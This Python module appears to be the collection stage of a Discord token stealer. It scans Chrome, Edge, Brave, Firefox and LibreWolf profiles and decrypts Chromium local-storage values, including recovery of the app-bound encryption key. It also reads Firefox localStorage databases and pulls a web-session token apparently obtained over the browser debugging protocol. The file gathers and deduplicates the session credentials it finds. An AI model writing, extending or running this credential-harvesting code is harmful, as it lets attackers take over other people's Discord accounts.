from __future__ import annotations

import sqlite3
from pathlib import Path
from typing import Callable

from abe import recover_app_bound_key
from browsers import (
    CHROMIUM_BROWSERS,
    FIREFOX_BROWSERS,
    _cleanup_copy,
    chromium_profiles,
    firefox_profiles,
    safe_copy,
    selected,
)
from crypto import chromium_master_key, decrypt_chromium_value
from discord import scan_plaintext_tokens, scan_token_blobs, valid_token
from models import DiscordToken

LogFn = Callable[[str], None]
_MAX_BLOB_BYTES = 96 * 1024 * 1024
_DISCORD_HINTS = ("discord.com", "discordapp.com", "discord", "token")


def _log(message: str, log: LogFn | None) -> None:
    if log:
        log(message)


def _dedupe(values: list[str]) -> list[str]:
    seen: set[str] = set()
    out: list[str] = []
    for value in values:
        if valid_token(value) and value not in seen:
            seen.add(value)
            out.append(value)
    return out


def scan_chromium_browser(
    browser: str,
    user_data: Path,
    log: LogFn | None = None,
) -> list[DiscordToken]:
    if not user_data.is_dir():
        return []
    local_state = user_data / "Local State"
    legacy_key = chromium_master_key(local_state) if local_state.is_file() else None
    abe_key: bytes | None = None
    abe_attempted = False

    results: list[DiscordToken] = []
    for profile_name, profile_path in chromium_profiles(user_data):
        leveldb = profile_path / "Local Storage" / "leveldb"
        if not leveldb.is_dir():
            continue

        for file in sorted(leveldb.iterdir()):
            if not file.is_file() or file.suffix.lower() not in {".ldb", ".log", ".manifest"}:
                continue
            _log(f"browser-tokens: {browser}/{profile_name}/{file.name}", log)
            try:
                if file.stat().st_size > _MAX_BLOB_BYTES:
                    continue
                data = file.read_bytes()
            except OSError:
                continue

            if not abe_attempted and b"v20" in data:
                abe_attempted = True
                abe_key = recover_app_bound_key(browser, user_data, log)

            tokens = scan_token_blobs(data, legacy_key, abe_key)
            tokens += scan_plaintext_tokens(data)

            for token in _dedupe(tokens):
                results.append(
                    DiscordToken(
                        source=f"{browser}/{profile_name} ({file.name})",
                        token=token,
                    )
                )
    return results


def _moz_storage_paths(profile_path: Path) -> list[Path]:
    return [
        profile_path / "webappsstore.sqlite",
        profile_path / "webappsstore2.sqlite",
    ]


def _moz_localstorage_paths(profile_path: Path) -> list[Path]:
    paths: list[Path] = []
    for root in ("storage/default", "storage-permanent/default"):
        base = profile_path / root
        if not base.is_dir():
            continue
        paths.extend(sorted(base.glob("*/ls/data.sqlite")))
    return paths


def _scan_gecko_localstorage(
    browser: str,
    profile_name: str,
    db: Path,
    log: LogFn | None,
) -> list[DiscordToken]:
    results: list[DiscordToken] = []
    origin = db.parents[1].name
    discord_origin = "discord" in origin.lower()
    if discord_origin:
        _log(f"browser-tokens: {browser}/{profile_name}/{origin}/ls/data.sqlite", log)
    tmp = safe_copy(db)
    if not tmp:
        return results
    try:
        con = sqlite3.connect(str(tmp), timeout=5)
        con.text_factory = bytes
        try:
            rows = con.execute("SELECT key, value FROM data").fetchall()
        except sqlite3.Error:
            rows = []
        con.close()

        for key, value in rows:
            if not isinstance(value, bytes):
                continue
            name = key.decode("utf-8", "replace") if isinstance(key, bytes) else str(key)
            for token in scan_plaintext_tokens(value):
                if valid_token(token):
                    results.append(
                        DiscordToken(
                            source=f"{browser}/{profile_name} ({origin} localStorage:{name})",
                            token=token,
                        )
                    )
        try:
            raw = db.read_bytes()[:_MAX_BLOB_BYTES]
            for token in scan_plaintext_tokens(raw):
                if valid_token(token):
                    results.append(
                        DiscordToken(
                            source=f"{browser}/{profile_name} ({origin} localStorage raw)",
                            token=token,
                        )
                    )
        except OSError:
            pass
    except sqlite3.Error as exc:
        _log(f"browser-tokens: {browser}/{profile_name}: {exc}", log)
    finally:
        _cleanup_copy(tmp)
    return results


def scan_gecko_browser(
    browser: str,
    base: Path,
    log: LogFn | None = None,
) -> list[DiscordToken]:
    if not base.is_dir():
        return []
    results: list[DiscordToken] = []

    for profile_name, profile_path in firefox_profiles(base):
        for db in _moz_localstorage_paths(profile_path):
            results.extend(_scan_gecko_localstorage(browser, profile_name, db, log))
        for db in _moz_storage_paths(profile_path):
            if not db.is_file():
                continue
            _log(f"browser-tokens: {browser}/{profile_name}/{db.name}", log)
            tmp = safe_copy(db)
            if not tmp:
                continue
            try:
                con = sqlite3.connect(str(tmp), timeout=5)
                con.text_factory = lambda b: b.decode("utf-8", errors="replace")
                cur = con.cursor()
                cur.execute("PRAGMA table_info(moz_webappsstore)")
                cols = {str(row[1]) for row in cur.fetchall()}
                if not cols:
                    continue
                value_col = "value" if "value" in cols else None
                if not value_col:
                    continue
                cur.execute(f"SELECT scope, key, {value_col} FROM moz_webappsstore")
                blob = b"\n".join(
                    str(row[2] or "").encode("utf-8", errors="replace")
                    for row in cur.fetchall()
                )
                for token in scan_plaintext_tokens(blob):
                    if valid_token(token):
                        results.append(
                            DiscordToken(
                                source=f"{browser}/{profile_name} ({db.name})",
                                token=token,
                            )
                        )
                con.close()
            except sqlite3.Error as exc:
                _log(f"browser-tokens: {browser}/{profile_name}: {exc}", log)
            finally:
                _cleanup_copy(tmp)

    seen: set[str] = set()
    unique: list[DiscordToken] = []
    for token in results:
        if valid_token(token.token) and token.token not in seen:
            seen.add(token.token)
            unique.append(token)
    return unique


def merge_web_token(
    browser_tokens: list[DiscordToken],
    web_token: str | None,
    web_browser: str | None,
) -> bool:
    if not web_token or not valid_token(web_token):
        return False
    source = f"{web_browser or 'browser'}/web session (CDP)"
    if any(t.token == web_token and t.source == source for t in browser_tokens):
        return False
    browser_tokens.append(DiscordToken(source=source, token=web_token))
    return True


def scan_all_browsers(
    browsers: list[str] | None = None,
    log: LogFn | None = None,
) -> tuple[list[DiscordToken], list[str]]:
    default = ["Chrome", "Edge", "Brave", "Firefox", "LibreWolf"]
    wanted = set(browsers or default)
    tokens: list[DiscordToken] = []
    scanned: list[str] = []

    for browser, path in CHROMIUM_BROWSERS.items():
        if selected(browser, wanted) and path.is_dir():
            scanned.append(browser)
            tokens.extend(scan_chromium_browser(browser, path, log))
    for browser, path in FIREFOX_BROWSERS.items():
        if selected(browser, wanted) and path.is_dir():
            scanned.append(browser)
            tokens.extend(scan_gecko_browser(browser, path, log))
    return tokens, scanned
